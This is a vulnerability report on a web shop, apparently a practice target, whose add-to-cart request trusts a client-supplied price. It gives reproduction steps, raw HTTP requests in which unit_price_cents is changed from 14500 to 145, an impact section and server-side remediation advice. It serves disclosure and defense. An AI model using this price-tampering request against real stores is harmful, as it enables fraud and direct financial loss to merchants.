## Title
**Client-Side Price Tampering Allows Unauthorized Purchase at a Reduced Price**

**Severity:** Critical

## Description

**Affected URL:** https://stitchly.pwnedbox.site/

The application is vulnerable to price tampering in the add-to-cart functionality. The server accepts the `unit_price_cents` parameter directly from the client without properly validating the product's actual price.

An attacker can intercept and modify the add-to-cart HTTP request using Burp Suite, changing the original product price from **$145.00 to $1.45**.

The application accepts the modified price and successfully adds the product to the cart at the manipulated amount, allowing an attacker to proceed with an order at a significantly reduced price.

## Steps to Reproduce

1. Navigate to https://stitchly.pwnedbox.site/.
2. Select a product with an original price of **$145.00**.
3. Add the product to the cart.
4. Intercept the `POST /index.php?action=add-to-cart` request using Burp Suite.
5. Locate the following parameter in the request body:

   `unit_price_cents=14500`

6. Modify the parameter to:

   `unit_price_cents=145`

   This changes the submitted price from $145.00 to $1.45.

7. Forward the modified request to the server.
8. Observe that the application accepts the manipulated price and successfully adds the product to the cart.
9. Proceed through the checkout/order process and verify that the order can be placed using the reduced price.

## POC (Proof of Concept)

**1. Original HTTP Request (Legitimate Price: $145.00)**

```http
POST /index.php?action=add-to-cart HTTP/2
Host: stitchly.pwnedbox.site
Content-Type: application/x-www-form-urlencoded

product_id=6&unit_price_cents=14500&size=XS&qty=1
```

**2. Modified HTTP Request (Tampered Price: $1.45)**

```http
POST /index.php?action=add-to-cart HTTP/2
Host: stitchly.pwnedbox.site
Content-Type: application/x-www-form-urlencoded

product_id=6&unit_price_cents=145&size=XS&qty=1
```

**3. Result**

The server accepts the modified request and adds the product to the cart at **$1.45 instead of the original $145.00**.

The order can then be successfully placed at the manipulated price.

**Screenshot **

<img width="1906" height="1022" alt="Screenshot 2026-12-01 122905" src="https://github.com/user-attachments/assets/f9b66537-5cc8-4093-99c6-9574b690e214" />
<img width="1917" height="695" alt="Screenshot 2026-12-01 122838" src="https://github.com/user-attachments/assets/c6e7983b-6182-4fdf-a7a0-01d70bd18123" />
<img width="1911" height="707" alt="Screenshot 2026-12-01 122758" src="https://github.com/user-attachments/assets/b1864aaa-b935-45e4-8146-13dedaa87c14" />


**Video PoC:**
```http
https://drive.google.com/file/d/14v06f5LDtbf8GHsLfEuX8ifTN-9B_Qn1/view?usp=sharing
```
## Impact

This vulnerability allows attackers to manipulate product prices and purchase products for significantly less than their intended selling price.

Potential impacts include:

- **Financial Loss:** Attackers can purchase products at attacker-controlled prices, causing direct financial losses to the business.
- **Unauthorized Discounts:** Products can be purchased at prices that were never authorized by the merchant.
- **Business Logic Bypass:** The application's pricing and checkout controls can be circumvented by modifying client-submitted parameters.
- **Repeated Exploitation:** An attacker could potentially exploit this issue across multiple products and orders, increasing the financial impact.
- **Inventory and Revenue Impact:** Successful fraudulent orders can result in inventory loss and revenue reduction.

## Remediation

1. Never trust client-submitted product prices or other financial values.
2. Remove the `unit_price_cents` parameter from client-controlled pricing logic.
3. Retrieve the actual product price directly from the server-side database using the submitted `product_id`.
4. Calculate the cart subtotal, discounts, taxes, and final order amount exclusively on the server.
5. Revalidate product prices during checkout and before order creation.
6. Ensure that modifying client-side request parameters cannot change the final payable amount.

## References

- [OWASP - Business Logic Security](https://owasp.org/www-community/attacks/Business_logic_vulnerability)
- [OWASP - Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
